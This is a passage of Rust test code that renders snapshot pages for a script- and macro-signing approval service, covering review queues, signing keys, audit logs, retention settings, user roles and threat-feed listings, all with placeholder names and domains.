            let new = Reading::of("a.ps1", content.as_bytes());
            page.remember(crate::changes::Before {
                changes: Some(crate::changes::sample(&old, &new, false)),
                refused: Some(crate::changes::TurnedDown {
                    mistaken: false,
                    why_mistaken: None,
                    id: Uuid::from_u128(8),
                    who: "Priya Nair (priya.nair@example.gov.au)".into(),
                    at: When(NOW - 86_400),
                    reason: Some("Add a way to test it without restarting anything.".into()),
                }),
                fresh: vec![true],
            });
            render(page.render())
        }),
        ("script-review-newer", {
            let mut page = script(Sample::Waiting, "alex");
            page.newer = Some(sent_again(false, None));
            render(page.render())
        }),
        ("script-review-newer-signed", {
            let mut page = script(Sample::Waiting, "alex");
            page.newer = Some(sent_again(false, Some(NOW - 60)));
            render(page.render())
        }),
        ("script-review-same-signed", {
            let mut page = script(Sample::Waiting, "alex");
            page.newer = Some(sent_again(true, Some(NOW - 60)));
            render(page.render())
        }),
        ("script-newer-author", {
            let mut page = script(Sample::Waiting, "sam");
            page.newer = Some(sent_again(false, None));
            render(page.render())
        }),
        ("script-review-same", {
            let (listed, content) = sample(Sample::Waiting);
            let mut page = shown(&listed, &content, "alex");
            let new = Reading::of("a.ps1", content.as_bytes());
            page.changes = Some(crate::changes::Changes {
                deleted: true,
                found: crate::changes::Found::Same,
                ..crate::changes::sample(&content, &new, false)
            });
            render(page.render())
        }),
        ("script-review-gone", {
            let (listed, content) = sample(Sample::Waiting);
            let mut page = shown(&listed, &content, "alex");
            let new = Reading::of("a.ps1", content.as_bytes());
            page.changes = Some(crate::changes::Changes {
                deleted: true,
                found: crate::changes::Found::Gone,
                ..crate::changes::sample(&content, &new, false)
            });
            render(page.render())
        }),
        ("script-review-unlike", {
            let (listed, content) = sample(Sample::Waiting);
            let mut page = shown(&listed, &content, "alex");
            let new = Reading::of("a.ps1", content.as_bytes());
            page.changes = Some(crate::changes::sample(&"Get-Date\r\n".repeat(60), &new, true));
            render(page.render())
        }),
        ("macros-review-changes", {
            let mut page = macros(Sample::Waiting, "alex");
            let file = |report: &str| {
                let file = office::sample::Sample::new("xlsm", "Private Sub Workbook_Open()\r\nEnd Sub\r\n");
                let file = file.with("Reports", office::Kind::Module, report).build();
                Reading::of("a.xlsm", &file)
            };
            let old = "Option Explicit\r\n\r\nPublic Sub SendMonthlyReport()\r\n    message.Display\r\nEnd Sub\r\n";
            let new = file(&old.replace("Display", "Send"));
            page.changes = Some(crate::changes::sample(&file(old).text, &new, false));
            render(page.render())
        }),
        ("script-own", render(script(Sample::Waiting, "sam").render())),
        ("script-withdrawn", render(withdrawn("alex").render())),
        ("script-replaced", render(replaced().render())),
        ("script-other-versions", {
            let mut page = script(Sample::Signed, "alex");
            page.others = 2;
            render(page.render())
        }),
        ("script-like-a-stopped-one", render(like_a_stopped_one().render())),
        ("script-like-one-elsewhere", render(like_one_elsewhere().render())),
        ("script-stopped-elsewhere", render(stopped_elsewhere().render())),
        ("script-from-a-build", render(from_a_build().render())),
        ("script-build-github", render(from_a_build_folder().render())),
        ("folder-from-a-build", {
            let mut page = folder("alex", &[Sample::Signed, Sample::Waiting, Sample::Waiting], "all");
            page.name = "tools, build 412".into();
            page.who = "example-org/tools on GitHub".into();
            page.build = crate::builds::Shown::of(&pipeline(GITHUB));
            render(page.render())
        }),
        ("script-build-gitlab", render(from_this_build(Sample::Signed, pipeline(GITLAB)).render())),
        ("script-build-record", {
            let mut page = from_this_build(Sample::Signed, pipeline(GITHUB));
            let key_id = Uuid::from_u128(99);
            page.has_attestation = true;
            page.attestation_key = Some((key_id, crate::manage::short_id(key_id), false));
            render(page.render())
        }),
        ("script-build-azure", render(from_this_build(Sample::Waiting, pipeline(AZURE)).render())),
        ("script-build-unknown", {
            let mut old = pipeline(GITHUB);
            old.claims.clear();
            render(from_this_build(Sample::Waiting, old).render())
        }),
        ("script-from-a-token", {
            let mut page = from_a_build();
            page.token_by = Some("an API token made by Kim Walker".into());
            render(page.render())
        }),
        ("script-hidden-text", render(hidden_text().render())),
        ("script-approved-once", render(approved_once("alex").render())),
        ("script-waiting-service", render({
            let mut page = waits_for_a_service("sam");
            page.can_stop = true;
            page.render()
        })),
        ("script-waiting-record-key", render(waits_for("build_record_key_unavailable", "priya").render())),
        ("script-record-key-off", {
            let mut page = ended_without_a_key();
            page.outcome.record_key_off();
            render(page.render())
        }),
        ("script-asked-again", render(asked_again("alex").render())),
        ("script-approval-lapsed", render(asked_again("sam").render())),
        ("script-still-needed", render(asked(true).render())),
        ("script-no-owner", {
            let mut page = script(Sample::Signed, "alex");
            page.shell = administrator("scripts");
            page.care = Some(Box::new(crate::owners::View { owner: None, heirs: heirs(), ..owner() }));
            let html = render(page.render());
            assert!(html.contains("No owner") && html.contains("Hand it to somebody else"));
            html
        }),
        ("script-owner-gone", {
            let mut page = script(Sample::Signed, "alex");
            page.care = Some(Box::new(crate::owners::View {
                gone: true,
                due: Some((When(NOW - 600_000), true)),
                answer: Some(("Lee Park (lee.park@example.gov.au)".into(), When(NOW - 32_000_000), "The print team runs it each Monday".into())),
                ..owner()
            }));
            let html = render(page.render());
            assert!(html.contains("They can\u{2019}t any more") && html.contains("Overdue"));
            assert!(!html.contains("Still needed</button>"));
            html
        }),
        ("script-signed", {
            let mut page = script(Sample::Signed, "sam");
            page.outcome.works_until(None, NOW);
            render(page.render())
        }),
        ("script-review-key-off", {
            let mut page = script(Sample::Waiting, "alex");
            page.cannot_sign("Your organisation has turned off the key it needs.");
            render(page.render())
        }),
        ("script-own-key-off", {
            let mut page = script(Sample::Waiting, "sam");
            page.cannot_sign("Your organisation has turned off the key it needs.");
            render(page.render())
        }),
        ("script-key-off", {
            let mut page = script(Sample::Signed, "sam");
            page.key_off();
            render(page.render())
        }),
        ("script-who-downloaded", {
            let mut page = script(Sample::Signed, "sam");
            (page.shell, page.can_hold, page.can_stop, page.downloads) = (administrator("scripts"), true, true, true);
            render(page.render())
        }),
        ("downloads", render(downloads("Budget 2027.xlsm", &["sam", "alex", "sam"]).render())),
        ("downloads-build", render(downloads("Get-LargeFiles.ps1", &[PIPELINE, PIPELINE]).render())),
        ("downloads-none", render(downloads("Get-LargeFiles.ps1", &[]).render())),
        ("script-can-hold", {
            let mut page = script(Sample::Signed, "sam");
            (page.shell, page.can_hold) = (administrator("scripts"), true);
            render(page.render())
        }),
        ("script-on-hold", {
            let mut page = script(Sample::Signed, "sam");
            (page.shell, page.can_hold) = (administrator("scripts"), true);
            page.hold = Some(on_hold(None));
            render(page.render())
        }),
        ("script-hold-ending", {
            let mut page = script(Sample::Signed, "sam");
            (page.shell, page.can_hold) = (administrator("scripts"), true);
            page.hold = Some(on_hold(Some(NOW + 50_000)));
            render(page.render())
        }),
        (
            "script-approved",
            render(script(Sample::Approved, "sam").render()),
        ),
        (
            "script-blocked",
            render(script(Sample::Blocked, "sam").render()),
        ),
        (
            "script-rejected",
            render(script(Sample::Rejected, "sam").render()),
        ),
        (
            "script-rejected-by-you",
            render(script(Sample::Rejected, "alex").render()),
        ),
        (
            "script-rejected-since",
            render({
                let mut page = script(Sample::Rejected, "sam");
                page.sent_since = Some((Uuid::from_u128(12), When(NOW - 600)));
                page.render()
            }),
        ),
        (
            "script-maybe-needs-another",
            render({
                let mut page = script(Sample::Approved, "sam");
                page.need = Some((false, crate::needs::CANT_TELL.into()));
                page.render()
            }),
        ),
        (
            "script-short-lived",
            render({
                let mut page = script(Sample::Approved, "drew");
                page.shell = administrator("scripts");
                page.rules = Some((
                    "scripts-review".into(),
                    "1, from anyone with the Approver role".into(),
                    Some("Scripts with nothing risky in them, and ones that only read about a computer"),
                ));
                page.rules_now = Some("Scripts with nothing risky in them");
                page.short_lived = vec!["Alex Chen (alex.chen@example.gov.au) was given the Approver role in Brigalow 1 minute before approving this, by Kim Tran (kim.tran@example.gov.au). It was taken away 9 minutes after, by Kim Tran (kim.tran@example.gov.au)".into()];
                page.render()
            }),
        ),
        ("audit-no-fingerprint", {
            let mut page = audit();
            page.lines = vec![];
            page.search = "8B65DA40321A9DC1CE0961924C5E74D5067EEFBA5737C34BB5E531151C1AAE72".into();
            render(page.render())
        }),
        (
            "folder-older",
            render({
                let mut page = folder("alex", &[Sample::Approved, Sample::Rejected, Sample::Signed], "all");
                page.unmet = vec![];
                page.older = Some(older_check(2, 0));
                page.render()
            }),
        ),
        (
            "folder-older-waiting",
            render({
                let mut page = folder("sam", &[Sample::Approved, Sample::Rejected, Sample::Signed], "all");
                page.unmet = vec![];
                let mut older = older_check(3, 2);
                (older.can_ask, older.gone, older.old_sandbox) = (false, 1, true);
                page.older = Some(older);
                page.render()
            }),
        ),
        (
            "script-older",
            render({
                let mut page = script(Sample::Approved, "alex");
                let mut older = older_check(1, 0);
                older.failed = Some(When(NOW - 600));
                page.older = Some(older);
                page.checked_by = crate::intake::checked_by(None);
                page.render()
            }),
        ),
        (
            "folder-hidden",
            render({
                let mut page = folder("sam", &[Sample::Approved, Sample::Rejected, Sample::Signed], "all");
                page.hidden = vec![(Uuid::from_u128(11), "Updates/Install-Updates.ps1".into())];
                page.render()
            }),
        ),
        (
            "script-rejected-before",
            render(script(Sample::Unexplained, "sam").render()),
        ),
        (
            "script-expired",
            render(script(Sample::Expired, "sam").render()),
        ),
        (
            "script-failed",
            render(script(Sample::Failed, "alex").render()),
        ),
        (
            "script-unsignable",
            render(script(Sample::Unsignable, "sam").render()),
        ),
        (
            "approvals",
            render(
                QueueTemplate {
                    shell: shell("requests"),
                    is_approver: true,
                    mine: vec![Pending {
                        before: Some("Changed since it was last signed"),
                        open_by: Some("Jo Nguyen".into()),
                        ticket: Some("INC-2041, before 5 pm".into()),
                        ..waiting("Restart-PrintSpooler.ps1", "Sam Riley", None)
                    }, Pending {
                        again: Some("Approved before by Priya Shah (priya@example.gov.au), which no longer counts. The file hasn\u{2019}t changed".into()),
                        ..waiting("Set-ShareQuota.ps1", "Lee Park", None)
                    }],
                    others: vec![
                        waiting("Remove-StaleProfiles.ps1", "You", Some("Jo Nguyen")),
                        waiting("agent-2.4.1-x64-installer.msi", "Sam Riley", Some("Jo Nguyen or Priya Shah")),
                    ],
                    decided: vec![
                        settled("Remove-OldProfiles.ps1", Sample::Rejected),
                        settled("Restart-IIS.ps1", Sample::Approved),
                        settled("agent-2.4.0-x64-installer.msi", Sample::Unexplained),
                    ],
                }
                .render(),
            ),
        ),
        (
            "approvals-folder",
            render({
                let source = |path: &str| Source {
                    folder: Uuid::from_u128(21),
                    name: "Finance scripts".into(),
                    path: path.into(),
                    created_at: NOW - 86400,
                };
                let many: Vec<_> = (0..34).map(|i| source(&format!("{i}.ps1"))).collect();
                let alone = Source {
                    folder: Uuid::from_u128(22),
                    ..source("Get-Status.ps1")
                };
                let mut rows = vec![(waiting("Restart-IIS.ps1", "Jo Nguyen", None), None)];
                rows.extend(many.iter().map(|s| (waiting(&s.path, "Sam Riley", None), Some(s))));
                rows.push((waiting("Get-Status.ps1", "Sam Riley", None), Some(&alone)));
                let mine = group(rows, Uuid::from_u128(1));
                // The one file from another folder is easier to open directly.
                let names: Vec<_> = mine.iter().map(|r| (r.name.as_str(), r.files)).collect();
                assert_eq!(
                    names,
                    [
                        ("Restart-IIS.ps1", None),
                        ("Finance scripts", Some(34)),
                        ("Get-Status.ps1", None)
                    ]
                );
                QueueTemplate {
                    shell: shell("requests"),
                    is_approver: true,
                    mine,
                    others: vec![],
                    decided: vec![],
                }
                .render()
            }),
        ),
        (
            "approvals-empty",
            render(
                QueueTemplate {
                    shell: Shell {
                        to_review: 0,
                        ..shell("requests")
                    },
                    is_approver: true,
                    mine: vec![],
                    others: vec![],
                    decided: vec![],
                }
                .render(),
            ),
        ),
        (
            "approvals-key-off",
            render({
                let mut dead = waiting("Old-Script.ps1", "Sam Riley", None);
                dead.href = "/orgs/x/scripts/dead".into();
                dead.key_off = true;
                let mut live = waiting("Restart-PrintSpooler.ps1", "Sam Riley", None);
                live.href = "/orgs/x/scripts/live".into();
                let mut other_dead = waiting("Remove-StaleProfiles.ps1", "You", Some("Jo Nguyen"));
                other_dead.key_off = true;
                QueueTemplate {
                    shell: shell("requests"),
                    is_approver: true,
                    mine: group(vec![(dead, None), (live, None)], Uuid::from_u128(1)),
                    others: group(vec![(other_dead, None)], Uuid::from_u128(1)),
                    decided: vec![],
                }
                .render()
            }),
        ),
        (
            "approvals-all-key-off",
            render({
                let mut dead = waiting("Old-Script.ps1", "Sam Riley", None);
                dead.key_off = true;
                QueueTemplate {
                    shell: shell("requests"),
                    is_approver: true,
                    mine: vec![dead],
                    others: vec![],
                    decided: vec![],
                }
                .render()
            }),
        ),
        (
            "script-long",
            render({
                let (listed, _) = sample(Sample::Waiting);
                let long = format!("$x = '{}'\n", "A".repeat(9000)) + &"Get-Date\n".repeat(12_345);
                view(shell("scripts"), &person("alex"), NOW, &listed, &Reading::of(&listed.intake.name, long.as_bytes()), 1, &people("alex")).render()
            }),
        ),
        (
            "users",
            render(
                UsersTemplate {
                    shell: administrator("users"),
                    search: String::new(),
                    waiting: vec![users::row(&user("Kim Tran", &[], &[], false), &[], ENTRA)],
                    people: vec![
                        users::row(&user("Alex Chen", &[Role::Approver, Role::Submitter], &[], false), &[], ENTRA),
                        users::row(&user("Jo Nguyen", &[Role::Submitter], &[Role::Approver], false), &[], ENTRA),
                        users::row(&user("Lee Park", &[Role::Submitter], &[], true), &[], ENTRA),
                        users::row(&user("Priya Shah", &[Role::OrgAdmin], &[], false), &[], ENTRA),
                        users::row(&user("Sam Riley", &[], &[Role::Submitter], false), &[], ENTRA),
                    ],
                    gaps: vec![],
                    cut_short: false,
                    tokens: vec![
                        users::TokenRow::new(&token(1, "priya", 3), &people("priya"), &["uploads".into()]),
                        users::TokenRow::new(&token(2, "alex", 26), &people("priya"), &["uploads".into()]),
                        users::TokenRow::new(&token(3, "alex", 9), &people("priya"), &["uploads-2027".into()]),
                    ],
                    builds: trusted_builds(),
                    projects: vec![],
                    project: None,
                    wide: vec![],
                    wide_groups: vec![],
                    groups: vec![],
                }
                .render(),
            ),
        ),
        ("users-teams", render(users_with_teams(None).render())),
        ("users-one-team", render(users_with_teams(Some(PAYROLL)).render())),
        ("user-in-teams", render(user_in_teams(&[], &[
            (Role::Approver, PAYROLL, false), (Role::Approver, PAYROLL, true), (Role::Submitter, FINANCE, true),
        ]).render())),
        ("user-with-both", render(user_in_teams(&[Role::Approver], &[(Role::Auditor, PAYROLL, false)]).render())),
        ("user-before-teams", {
            let user = user("Jo Nguyen", &[], &[Role::Submitter], false);
            let mut page = users::view(administrator("users"), &user, false, None, &provider(), Takes::default());
            page.in_projects(&user, &team_names(), &provider(), false);
            render(page.render())
        }),
        ("users-gaps", {
            let users = [
                user("Alex Chen", &[Role::Approver], &[], false),
                user("Jo Nguyen", &[Role::Approver], &[], true),
                user("Priya Shah", &[Role::OrgAdmin, Role::KeyCustodian], &[], false),
                User {
                    address_moved: true,
                    ..user("Sam Riley", &[Role::Submitter], &[], false)
                },
            ];
            let page = users::ListTemplate {
                shell: administrator("users"),
                search: String::new(),
                waiting: vec![],
                people: users.iter().map(|u| users::row(u, &[], ENTRA)).collect(),
                gaps: users::gaps(&users, false),
                cut_short: false,
                tokens: vec![],
                builds: vec![],
                projects: vec![],
                project: None,
                wide: vec![],
                wide_groups: vec![],
                groups: vec![],
            };
            render(page.render())
        }),
        (
            "user",
            render(
                users::view(
                    administrator("users"),
                    &user("Jo Nguyen", &[Role::Submitter], &[Role::Approver], false),
                    false,
                    Some("you".into()),
                    &provider(),
                    EVERYTHING,
                )
                .render(),
            ),
        ),
        ("user-owns", {
            let user = user("Lee Park", &[Role::Submitter], &[], true);
            let mut page = users::view(administrator("users"), &user, false, Some("you".into()), &provider(), Takes::default());
            (page.owns, page.heirs) = (14, heirs());
            let html = render(page.render());
            assert!(html.contains("Lee Park looks after 14 signed files") && html.contains("Hand them to somebody else"));
            html
        }),
        ("user-tokens", {
            let user = user("Jo Nguyen", &[Role::Submitter], &[Role::OrgAdmin], false);
            let mut page = users::view(administrator("users"), &user, false, Some("you".into()), &provider(), Takes::default());
            page.tokens = 2;
            let html = render(page.render());
            let words = "Jo Nguyen made 2 API tokens that still work.</strong> If they stop being an administrator, they stop too";
            assert!(html.contains(words));
            (page.tokens, page.paused) = (0, 1);
            let paused = render(page.render());
            assert!(paused.contains("Jo Nguyen made an API token that doesn\u{2019}t work now,</strong> because") && !paused.contains("still work"));
            html
        }),
        ("user-too-many-groups", {
            let user = User { groups_left_out: true, ..user("Lee Park", &[], &[], false) };
            render(users::view(administrator("users"), &user, false, None, &provider(), Takes::default()).render())
        }),
        (
            "user-blocked",
            render({
                let user = user("Lee Park", &[Role::Submitter], &[], true);
                let mut page = users::view(administrator("users"), &user, false, Some("you".into()), &provider(), Takes::default());
                page.done = users::done("block", "Lee Park");
                page
            }
            .render()),
        ),
        (
            "overview-administrator",
            render(
                HomeTemplate {
                    shell: Shell {
                        failing_feeds: vec!["Backup".into()],
                        ..administrator("overview")
                    },
                    ..overview("alex")
                }
                .render(),
            ),
        ),
        (
            "macro-checking",
            render(macros(Sample::Checking, "alex").render()),
        ),
        (
            "macro-review",
            render(macros(Sample::Waiting, "alex").render()),
        ),
        ("macro-own", render(macros(Sample::Waiting, "sam").render())),
        ("macro-words-hidden", render(macro_words(HIDES).render())),
        ("macro-words-nothing", render(macro_words(PLAIN).render())),
        (
            "installer-review",
            render(program("Example-Tools-Setup.msi", Sample::Waiting, "alex").render()),
        ),
        (
            "installer-own",
            render(program("Example-Tools-Setup.msi", Sample::Waiting, "sam").render()),
        ),
        (
            "installer-checking",
            render(program("Example-Tools-Setup.msi", Sample::Checking, "sam").render()),
        ),
        (
            "installer-signed",
            render(program("Example-Tools-Setup.msi", Sample::Approved, "sam").render()),
        ),
        (
            "installer-blocked",
            render(program("Printer-Helper.msi", Sample::Blocked, "sam").render()),
        ),
        (
            "program-review",
            render(program("Asset-Label-Printer.exe", Sample::Waiting, "alex").render()),
        ),
        (
            "macro-signed",
            render(macros(Sample::Approved, "sam").render()),
        ),
        (
            "macro-blocked",
            render(macros(Sample::Blocked, "sam").render()),
        ),
        (
            "macro-rejected",
            render(macros(Sample::Rejected, "sam").render()),
        ),
        (
            "scripts-with-everything",
            render(
                ListTemplate {
                    takes: EVERYTHING,
                    accept: choices(EVERYTHING, None).1,
                    ..list("sam", Show::All, rows("sam"))
                }
                .render(),
            ),
        ),
        (
            "scripts-with-macros",
            render(
                ListTemplate {
                    takes: MACROS,
                    accept: choices(MACROS, None).1,
                    ..list("sam", Show::All, rows("sam"))
                }
                .render(),
            ),
        ),
        (
            "scripts-limited",
            render(
                ListTemplate {
                    accept: choices(EVERYTHING, Some(&["psm1".into(), "psd1".into()])).1,
                    only: Some(vec!["psm1".into(), "psd1".into()]),
                    ..list("sam", Show::All, rows("sam"))
                }
                .render(),
            ),
        ),
        (
            "user-yourself",
            render(
                users::view(
                    administrator("users"),
                    &user("Priya Shah", &[Role::OrgAdmin], &[], false),
                    true,
                    None,
                    &provider(),
                    EVERYTHING,
                )
                .render(),
            ),
        ),
        ("threats", render(threat_lists(true).render())),
        ("threats-quiet", render(threat_lists(false).render())),
        ("threats-taken-out", {
            let mut page = threat_lists(true);
            page.late_count = 140;
            page.withdrawn = {
            let one = (Uuid::from_u128(13), "Get-Downloads.ps1".into());
            let more = (Uuid::from_u128(14), "Copy-Reports.ps1".into());
            vec![
                Withdrawn {
                    feed: "Example CERT".into(),
                    listed: "cdn.example.net".into(),
                    count: 212,
                    files: vec![one.clone(), more],
                },
                Withdrawn {
                    feed: "Industry sharing group".into(),
                    listed: "files.example.net".into(),
                    count: 1,
                    files: vec![one],
                },
            ]
            };
            render(page.render())
        }),
        (
            "threats-none",
            render(
                ThreatsTemplate {
                    shell: administrator("threats"),
                    feeds: vec![],
                    late: vec![],
                    late_count: 0,
                    withdrawn: vec![],
                    can_allow: true,
                }
                .render(),
            ),
        ),
        ("email", render(email(None).render())),
        ("retention", {
            let mut page = retention(Some(-86_400 * 40));
            page.holds = vec![on_hold(None), on_hold(Some(NOW + 50_000))];
            render(page.render())
        }),
        ("retention-none", render(retention(None).render())),
        ("retention-starting", render(retention(Some(86_000)).render())),
        ("retention-auditor", {
            let mut page = retention(Some(-86_400 * 40));
            page.can_change = false;
            page.shell.can_manage_users = false;
            page.shell.role = "Auditor".into();
            render(page.render())
        }),
        ("retention-review", {
            let mut page = retention(None);
            page.review = crate::retention::Review {
                months: "12".into(),
                chosen: Some(12),
                changed: Some(("Priya Shah".into(), When(NOW - 9_000_000))),
                saved: true,
                soon: 9,
                overdue: 3,
                ..Default::default()
            };
            let html = render(page.render());
            assert!(html.contains("every 12 months") && html.contains("3 files are</a>") || html.contains("3 files are overdue"));
            html
        }),
        ("retention-review-error", {
            let mut page = retention(None);
            page.review.months = "0".into();
            page.review.error = Some("Months must be a whole number from 1 to 36, or empty to ask nobody.".into());
            render(page.render())
        }),
        ("overview-due", {
            let own_due = brigalow_store::owners::Counts { soon: 2, overdue: 1 };
            render(HomeTemplate { own_due, ..overview("sam") }.render())
        }),
        ("overview-overdue", {
            render(HomeTemplate { shell: administrator("overview"), overdue: 12, ..overview("priya") }.render())
        }),
        ("retention-error", {
            let mut page = retention(Some(-86_400 * 40));
            page.signed_error = Some(crate::retention::wrong("signed files"));
            page.signed = "3 months".into();
            render(page.render())
        }),
        ("script-kept", {
            let mut page = script(Sample::Signed, "sam");
            page.outcome.works_until(None, NOW);
            page.outcome.kept_until(NOW + 86_400 * 90);
            render(page.render())
        }),
        ("script-no-timestamp", {
            let mut page = script(Sample::Signed, "sam");
            page.outcome.works_until(Some(NOW + 86_400 * 212), NOW);
            render(page.render())
        }),
        ("script-deleted", {
            let (mut listed, _) = sample(Sample::Signed);
            listed.deleted_at = Some(NOW - 7200);
            let reading = Reading::default();
            render(view(developer("scripts"), &person("sam"), NOW, &listed, &reading, 1, &people("sam")).render())
        }),
        (
            "email-failing",
            render(email(Some("Brigalow isn\u{2019}t allowed to send from this mailbox.")).render()),
        ),
        (
            "email-none",
            render(
                EmailTemplate {
                    shell: administrator("email"),
                    sender: None,
                    tested: false,
                }
                .render(),
            ),
        ),
        ("script-listed", {
            let (listed, content) = sample(Sample::Signed);
            let mut page = view(shell("scripts"), &person("alex"), NOW, &listed, &Reading::of(&listed.intake.name, content.as_bytes()), 1, &people("alex"));
            page.stop();
            page.listed_since = Some(ListedSince {
                why: "Mentions updates.example.net, which is on the Example CERT threat list as \u{201c}Loader C2\u{201d}.".into(),
                at: When(NOW - 1200),
                withdrawn: false,
            });
            render(page.render())
        }),
        ("script-listed-taken-out", {
            let mut page = script(Sample::Signed, "drew");
            page.listed_since = Some(ListedSince {
                why: "Mentions cdn.example.net, which was on the Example CERT threat list.".into(),
                at: When(NOW - 7200),
                withdrawn: true,
            });
            render(page.render())
        }),
        ("script-mistaken", {
            let (mut listed, content) = sample(Sample::Rejected);
            let request = listed.request.as_mut().unwrap();
            request.failure = Some(brigalow_core::policy::MISTAKEN.into());
            let mut page = shown(&listed, &content, "sam");
            page.why_mistaken = Some("I meant Get-OldReports.ps1, which was open in another tab.".into());
            render(page.render())
        }),
        (
            "sign-in-over",
            render(crate::web::LogoutTemplate { url: "#".into() }.render()),
        ),
        ("about", {
            let page = help::AboutTemplate { shell: developer("help"), built_from: Some("ec92fe23dfb1fbbdc0038bce23191657b1ee73d8") };
            let html = render(page.render());
            assert!(html.contains(crate::VERSION) && html.contains("ec92fe23") && html.contains("/about/notices\""));
            // Nobody has assessed it, and the page that says what it is mustn't leave that out.
            assert!(html.contains("None. Nobody outside the project has assessed or tested Brigalow"));
            html
        }),
        (
            "help",
            render(help::index(developer("help"), &person("sam")).render()),
        ),
        (
            "help-administrator",
            render({
                let priya = Principal {
                    roles: vec![Role::OrgAdmin],
                    ..person("alex")
                };
                help::index(administrator("help"), &priya).render()
            }),
        ),
        ("audit-log", render(audit().render())),
        ("audit-spreadsheet", {
            let mut page = audit();
            let print = "8b65da40321a9dc1ce0961924c5e74d5067eefba5737c34bb5e531151c1aae72";
            let event = Event {
                org_id: Uuid::from_u128(1),
                at: (NOW - 86400) * 1000,
                actor: "alex".into(),
                action: "export.made".into(),
                subject: Uuid::from_u128(1).to_string(),
                details: serde_json::json!({"file":"brigalow-signed-files.csv","sha256":print}),
            };
            let entry = AuditEntry::new(790, GENESIS.to_string(), event).unwrap();
            let line = log::line(&entry, Uuid::from_u128(1), &people("priya"), &Default::default());
            (page.lines, page.search) = (vec![line], print.to_uppercase());
            render(page.render())
        }),
        ("keys", {
            let mut soon = signing_key(100, KeyState::Active, Purpose::Release);
            soon.offline = true;
            let mut renews = signing_key(102, KeyState::Active, Purpose::Intake);
            renews.profile_ekus = vec!["1.3.6.1.4.1.311.97.1".into()];
            renews.trust = TrustTier::ExternalCa;
            renews.anchor = Some("Microsoft Identity Verification".into());
            let mut fresh = signing_key(101, KeyState::Generated, Purpose::Test);
            (fresh.trust, fresh.anchor) = (TrustTier::Untrusted, None);
            let mut page = crate::manage::keys_view(
                Shell { role: "Key custodian".into(), expiring_keys: 1, ..administrator("keys") },
                &[signing_key(103, KeyState::Active, Purpose::Intake), soon, renews, fresh],
                &[(Uuid::from_u128(2), "Internal scripts".into())],
                Some(&crate::keys::KeyService {
                    backend: std::sync::Arc::new(brigalow_crypto::software::Software::new(true).unwrap()),
                    id: "hsm-sydney".into(),
                    anchors: vec![],
                }),
                &Default::default(),
                &Default::default(),
                true,
                NOW,
                Default::default(),
                None,
            );
            page.makes.pop();
            (page.rows[0].expiry_tone, page.rows[0].expiry_label) = ("ok", "212 days left".into());
            (page.rows[1].expiry_tone, page.rows[1].expiry_label) =
                ("warn", "Expires in 9 days".into());
            page.expiring_count = 1;
            render(page.render())
        }),
        ("overview-key-revoked", {
            let halt = halt(&[(103, crate::intake::Stops::Revoked)]);
            render(HomeTemplate { shell: administrator("overview"), halt, ..overview("priya") }.render())
        }),
        ("overview-key-off-custodian", {
            let halt = halt(&[(103, crate::intake::Stops::Off)]);
            let uploads = Some(Summary { all: false, recent: vec![] });
            render(HomeTemplate { shell: custodian("overview"), can_manage: false, uploads, halt, ..overview("cam") }.render())
        }),
        ("overview-two-keys", {
            let halt = halt(&[(103, crate::intake::Stops::Ended), (104, crate::intake::Stops::Unknown)]);
            render(HomeTemplate { shell: administrator("overview"), halt, ..overview("priya") }.render())
        }),
        ("overview-key-unsure", {
            let halt = halt(&[(103, crate::intake::Stops::Unknown)]);
            render(HomeTemplate { shell: administrator("overview"), halt, ..overview("priya") }.render())
        }),
        ("overview-second-person", {
            let shell = Shell {
                role: "Key custodian, Administrator".into(),
                to_confirm: 2,
                to_activate: vec![Uuid::from_u128(101)],
                ..administrator("overview")
            };
            render(HomeTemplate { shell, ..overview("priya") }.render())
        }),
        ("scripts-custodian", {
            let mut page = list("cam", Show::All, vec![]);
            page.shell = custodian("scripts");
            (page.can_upload, page.all) = (false, false);
            render(page.render())
        }),
        ("scripts-waits", {
            let mut page = list("sam", Show::All, rows("sam"));
            page.no_key = Some(crate::intake::NoKey {
                heading: "Files have to wait before they\u{2019}re signed".into(),
                why: "Brigalow can\u{2019}t tell whether a signing certificate was revoked.".into(),
                then: crate::intake::STILL_UPLOAD,
            });
            render(page.render())
        }),
        ("keys-revoked", {
            let chain = stranger().chain;
            let mut keys = [
                signing_key(103, KeyState::Disabled, Purpose::Intake),
                signing_key(104, KeyState::Active, Purpose::Release),
            ];
            keys.iter_mut().for_each(|k| k.chain = chain.clone());
            let said = crate::revocation::Said {
                revoked: [keys[0].key.id].into(),
                unknown: [keys[1].key.id].into(),
                ..Default::default()
            };
            let mut page = keys_page(custodian("keys"), &keys, &said);
            page.halt = halt(&[(103, crate::intake::Stops::Revoked)]);
            render(page.render())
        }),
        ("keys-off-where-kept", {
            let keys = [
                signing_key(103, KeyState::Active, Purpose::Intake),
                signing_key(104, KeyState::Active, Purpose::Intake),
            ];
            let said = crate::revocation::Said {
                kept_off: [keys[0].key.id].into(),
                ..Default::default()
            };
            let mut page = keys_page(custodian("keys"), &keys, &said);
            page.halt = halt(&[(103, crate::intake::Stops::KeptOff)]);
            page.unready = unready();
            render(page.render())
        }),
        ("key-off-where-kept", {
            let mut page = key_page(&signing_key(103, KeyState::Active, Purpose::Intake), false);
            page.kept_off = true;
            render(page.render())
        }),
        ("policies-missing-in-projects", {
            let mut page = policies_template(false, "uploads");
            page.missing_in = unready();
            render(page.render())
        }),
        (
            "overview-unready",
            render(HomeTemplate { unready: unready(), ..overview("priya") }.render()),
        ),
        ("scripts-not-yet", {
            let mut page = list("sam", Show::All, rows("sam"));
            page.no_key = Some(crate::intake::NoKey {
                heading: "Files can\u{2019}t be signed here yet".into(),
                why: "A key custodian has to add the project\u{2019}s signing key, and then an administrator has to make its policies.".into(),
                then: crate::intake::NOT_TAKEN,
            });
            render(page.render())
        }),
        ("keys-waiting", {
            let mut ready = signing_key(101, KeyState::Certified, Purpose::Intake);
            ready.chain = stranger().chain;
            let shell = Shell { to_activate: vec![ready.key.id], ..custodian("keys") };
            render(keys_page(shell, &[ready, stranger()], &Default::default()).render())
        }),
        ("key-issuer-missing", {
            let mut page = key_page(&stranger(), false);
            page.certs.truncate(1);
            render(page.render())
        }),
        ("policies-revoked", {
            let mut page = policies_template(true, "uploads");
            page.halt = halt(&[(103, crate::intake::Stops::Revoked)]);
            page.policies.iter_mut().take(2).for_each(|p| p.key_why = "Certificate revoked");
            render(page.render())
        }),
        ("policies-lab", {
            let page = policies_in(true, false, "uploads");
            render(page.render())
        }),
        (
            "overview-setup",
            render(
                HomeTemplate {
                    shell: Shell { to_review: 0, to_admit: 0, ..administrator("overview") },
                    setup_next: Some("get the key a certificate"),
                    uploads: Some(Summary { all: true, recent: vec![] }),
